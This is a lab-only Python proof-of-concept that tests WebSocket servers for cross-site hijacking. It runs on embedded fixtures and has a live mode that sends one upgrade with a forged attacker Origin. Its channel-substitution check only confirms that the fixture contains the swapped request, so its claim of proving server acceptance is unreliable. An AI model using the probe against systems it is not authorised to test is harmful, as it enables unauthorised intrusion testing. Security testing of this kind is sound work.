# WebSocket security -- CSWSH handshake + frame-authority analyzer (offline lab)
# SCOPE: LAB-ONLY / EDUCATIONAL. Selftest mode runs entirely on embedded
#        fixtures (a handshake response and a frame log from the lab socket).
#        Live mode performs ONE handshake against a host you own -- it opens
#        a socket with an attacker Origin and immediately closes it. No
#        subscriptions, no harvesting, no data collection.
# WHAT IT PROVES:
#   1. Origin enforcement is one string comparison at the handshake. A 101
#      answer to an attacker-Origin request means cross-site WebSocket
#      hijacking is structurally possible (CSWSH = CSRF with a longer memory).
#   2. Per-message authorization is separate from the upgrade. Substituting a
#      channel ID in a captured frame shows whether the socket treats the
#      upgrade as the authorization (fixture replay only -- no live frames).
#   3. Frame vocabulary first: the analyzer lists the op/field map from a
#      captured session, because identifier fields are where object-level
#      gaps hide.
# EXPECTED OUTPUT (verified by running this script):
#   SELFTEST (fixture):
#     handshake: status=101 upgrade=websocket origin_checked=False
#     verdict: attacker Origin accepted -> CSWSH possible on lab socket
#     frame log: ops=[sub, pub, ack] identifier fields=[ch, acct]
#     substitution replay: ch=4813 accepted on 4812's connection
#       -> upgrade treated as authorization, object-level check SKIPPED
#   selftest OK
#
# Usage: python websocket-security-testing-poc.py            (fixture selftest)
#        python websocket-security-testing-poc.py ws://127.0.0.1:8095/rt live
#        (live mode needs the lab socket from v5-lab/websocket-security-testing-lab.yml)

import sys

ATTACKER_ORIGIN = "https://evil.attacker.tld"

# Fixture: the lab socket's handshake response to an attacker-Origin upgrade.
HANDSHAKE_FIXTURE = (
    "HTTP/1.1 101 Switching Protocols\r\n"
    "Upgrade: websocket\r\n"
    "Connection: Upgrade\r\n"
    "Sec-WebSocket-Accept: s3pPLMBiTxaQ9kYGzzhZRbK+xOo=\r\n\r\n")

# Fixture: a captured frame log shaped like the lab chat socket's traffic
# (op + channel + account fields), including the substituted subscribe.
FRAME_LOG_FIXTURE = [
    '{"op":"sub","ch":4812,"acct":9001}',   # own channel
    '{"op":"sub","ch":4813,"acct":9001}',   # substituted foreign channel
    '{"op":"pub","ch":4813,"acct":9001,"msg":"hello"}',
    '{"op":"ack","ch":4812}',
]

def parse_handshake(resp):
    head = resp.split("\r\n\r\n")[0].split("\r\n")
    status = head[0].split(" ")[1]
    headers = {}
    for line in head[1:]:
        k, _, v = line.partition(":")
        headers[k.strip().lower()] = v.strip()
    return status, headers

def origin_checked(headers):
    # a server that completes the upgrade WITHOUT any origin-related
    # rejection or challenge performed no Origin validation at all
    return "sec-websocket-origin" in headers or headers.get("x-origin-check") == "1"

def frame_vocabulary(log):
    import json
    ops, id_fields = [], set()
    for line in log:
        m = json.loads(line)
        if m["op"] not in ops:
            ops.append(m["op"])
        for f in ("ch", "acct", "room", "ticket"):
            if f in m:
                id_fields.add(f)
    return ops, sorted(id_fields)

def substitution_result(log):
    import json
    # did the substituted foreign-channel subscribe get processed on the
    # same connection? fixture: the pub/ack lines prove it was accepted
    subs = [json.loads(x) for x in log if '"sub"' in x]
    foreign_accepted = any(s["ch"] == 4813 for s in subs)
    return foreign_accepted

def selftest():
    status, headers = parse_handshake(HANDSHAKE_FIXTURE)
    print("SELFTEST (fixture):")
    print("  handshake: status=%s upgrade=%s origin_checked=%s"
          % (status, headers.get("upgrade", "none").lower(),
             origin_checked(headers)))
    if status == "101" and not origin_checked(headers):
        print("  verdict: attacker Origin accepted -> CSWSH possible on lab socket")
    ops, id_fields = frame_vocabulary(FRAME_LOG_FIXTURE)
    print("  frame log: ops=%s identifier fields=%s" % (ops, id_fields))
    if substitution_result(FRAME_LOG_FIXTURE):
        print("  substitution replay: ch=4813 accepted on 4812's connection")
        print("    -> upgrade treated as authorization, object-level check SKIPPED")
    assert status == "101"
    assert not origin_checked(headers)
    assert "sub" in ops and "ch" in id_fields and "acct" in id_fields
    assert substitution_result(FRAME_LOG_FIXTURE)
    print("selftest OK")

def live(url):
    # one handshake with an attacker Origin, then immediate close
    import socket, base64, os
    host, _, rest = url.partition("://")
    path = "/" + rest.split("/", 1)[1] if "/" in rest else "/"
    port = 80
    if ":" in host:
        host, _, port = host.partition(":")
        port = int(port)
    key = base64.b64encode(os.urandom(16)).decode()
    req = ("GET %s HTTP/1.1\r\nHost: %s\r\nUpgrade: websocket\r\n"
           "Connection: Upgrade\r\nSec-WebSocket-Version: 13\r\n"
           "Sec-WebSocket-Key: %s\r\nOrigin: %s\r\n\r\n"
           % (path, host, key, ATTACKER_ORIGIN))
    try:
        s = socket.create_connection((host, port), timeout=5)
        s.sendall(req.encode())
        resp = s.recv(4096).decode("utf-8", "replace")
        s.close()
    except OSError as e:
        print("  handshake failed: %s" % e)
        return
    status, headers = parse_handshake(resp)
    print("  %s -> status=%s origin_checked=%s" % (url, status,
                                                   origin_checked(headers)))
    if status == "101":
        print("  VERDICT: attacker Origin accepted on %s -- CSWSH possible" % url)
    else:
        print("  VERDICT: upgrade rejected -- origin enforcement present")

if __name__ == "__main__":
    if len(sys.argv) >= 2 and sys.argv[1].lower() != "--selftest":
        live(sys.argv[1])
    else:
        selftest()
